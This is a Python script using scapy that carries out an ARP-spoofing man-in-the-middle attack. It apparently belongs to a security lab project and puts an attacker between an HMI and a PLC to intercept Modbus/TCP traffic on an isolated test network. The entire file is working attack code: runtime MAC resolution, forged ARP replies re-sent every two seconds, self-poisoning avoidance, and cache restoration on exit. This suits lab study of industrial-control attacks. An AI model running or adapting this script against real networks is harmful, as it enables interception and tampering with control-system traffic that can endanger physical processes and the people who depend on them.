#!/usr/bin/env python3
# arp_poison.py  —  CPS Security Project #28, Lane B (the ARP-spoofing attack)
#
# Puts the attacker (172.30.0.66) between the HMI and the PLC on the isolated
# lab network 172.30.0.0/24 as a TRANSPARENT man-in-the-middle:
#   - tell the HMI  "the PLC (172.30.0.20) is at MY mac"
#   - tell the PLC  "the HMI (172.30.0.10) is at MY mac"
# Both victims then send their Modbus/TCP traffic to the attacker. IP forwarding
# is already ON in the attacker container, so the kernel relays each packet to
# the real destination -> the link keeps working while we sit in the middle.
# On Ctrl-C we send the CORRECT mappings back so the ARP caches heal.
#
# Spec: scapy only, no CLI args, no interactive input, never hardcode a MAC
# (resolve at runtime), re-poison every ~2 s, forged replies go to the broadcast
# MAC, do NOT touch IP forwarding.
#
# Integration fix (v2): the broadcast poison also reaches the attacker's OWN
# ARP cache, so the attacker would forward every packet to itself (a loop until
# TTL runs out) and the link breaks. We therefore pin the victims' real MACs on
# the attacker as permanent neighbour entries (iproute2 `ip`, no extra library)
# before poisoning, and remove the pins on exit.

import subprocess
import sys
import time

from scapy.all import ARP, Ether, sendp, getmacbyip, get_if_hwaddr, conf

conf.verb = 0  # keep scapy quiet; we print our own status lines

# --- the only addresses we are allowed to use (facts about the built lab) ---
HMI_IP = "172.30.0.10"
PLC_IP = "172.30.0.20"
BROADCAST = "ff:ff:ff:ff:ff:ff"
REPOISON_INTERVAL = 2       # seconds; ARP caches time out, so we refresh
RESTORE_ROUNDS = 5          # how many healing replies to send on exit


def resolve_mac(ip, tries=10, delay=1):
    """Resolve the REAL MAC of an IP at runtime (never hardcoded).

    getmacbyip sends an ARP request and returns the answer; on a freshly built
    lab the neighbour may not reply instantly, so we retry briefly.
    """
    for _ in range(tries):
        mac = getmacbyip(ip)
        if mac:
            return mac
        time.sleep(delay)
    print(f"[!] could not resolve MAC for {ip} — is the lab up?")
    sys.exit(1)


def pin_mac(ip, mac, iface):
    """Lock ip -> real mac in the attacker's own ARP cache.

    Our broadcast poison is also seen by our own kernel; a PERMANENT entry
    cannot be overwritten by ARP replies, so we keep forwarding to the real host.
    """
    subprocess.run(
        ["ip", "neigh", "replace", ip, "lladdr", mac, "dev", iface, "nud", "permanent"],
        check=True,
    )


def unpin_mac(ip, iface):
    """Drop the permanent entry; the kernel re-learns it normally afterwards."""
    subprocess.run(["ip", "neigh", "del", ip, "dev", iface], check=False)


def poison_reply(victim_ip, victim_mac, spoof_ip, my_mac):
    """An ARP *reply* (op=2) claiming spoof_ip is at my_mac, aimed at the victim.

    psrc/hwsrc = what we CLAIM (the IP we impersonate, our MAC).
    pdst/hwdst = who we send it to (the victim's IP/MAC).
    The Ethernet frame is sent to the broadcast MAC so it reaches the victim
    (and is visible to the passive monitor).
    """
    return (
        Ether(dst=BROADCAST, src=my_mac)
        / ARP(op=2, psrc=spoof_ip, hwsrc=my_mac, pdst=victim_ip, hwdst=victim_mac)
    )


def correct_reply(victim_ip, victim_mac, real_ip, real_mac, my_mac):
    """A truthful ARP reply (real_ip is at real_mac) to heal a poisoned cache.

    The ARP payload carries the real MAC, but the Ethernet frame is sent from
    OUR MAC: forging the victim's MAC as the frame source would make the switch
    (the Docker bridge) learn that MAC on our port and black-hole its traffic.
    """
    return (
        Ether(dst=BROADCAST, src=my_mac)
        / ARP(op=2, psrc=real_ip, hwsrc=real_mac, pdst=victim_ip, hwdst=victim_mac)
    )


def main():
    iface = str(conf.iface)  # scapy 2.5 gives an object; `ip` needs the name
    my_mac = get_if_hwaddr(iface)

    print(f"[*] attacker interface {iface}  MAC {my_mac}")
    print("[*] resolving the real MACs of the two victims ...")
    hmi_mac = resolve_mac(HMI_IP)
    plc_mac = resolve_mac(PLC_IP)
    print(f"[+] HMI  {HMI_IP} is really at {hmi_mac}")
    print(f"[+] PLC  {PLC_IP} is really at {plc_mac}")

    # pre-build the two poison frames (both directions)
    to_hmi = poison_reply(HMI_IP, hmi_mac, PLC_IP, my_mac)  # HMI thinks PLC = me
    to_plc = poison_reply(PLC_IP, plc_mac, HMI_IP, my_mac)  # PLC thinks HMI = me

    try:
        pin_mac(HMI_IP, hmi_mac, iface)
        pin_mac(PLC_IP, plc_mac, iface)
        print("[*] pinned the real MACs on the attacker (no self-poisoning)")

        print("[*] poisoning both directions (Ctrl-C to stop and restore) ...")
        try:
            while True:
                sendp([to_hmi, to_plc], iface=iface, verbose=False)
                time.sleep(REPOISON_INTERVAL)
        except KeyboardInterrupt:
            print("\n[*] restoring the real ARP mappings ...")
            heal_hmi = correct_reply(HMI_IP, hmi_mac, PLC_IP, plc_mac, my_mac)
            heal_plc = correct_reply(PLC_IP, plc_mac, HMI_IP, hmi_mac, my_mac)
            for _ in range(RESTORE_ROUNDS):
                sendp([heal_hmi, heal_plc], iface=iface, verbose=False)
                time.sleep(0.3)
            print("[+] done — caches healed, link restored.")
    finally:
        unpin_mac(HMI_IP, iface)
        unpin_mac(PLC_IP, iface)


if __name__ == "__main__":
    main()
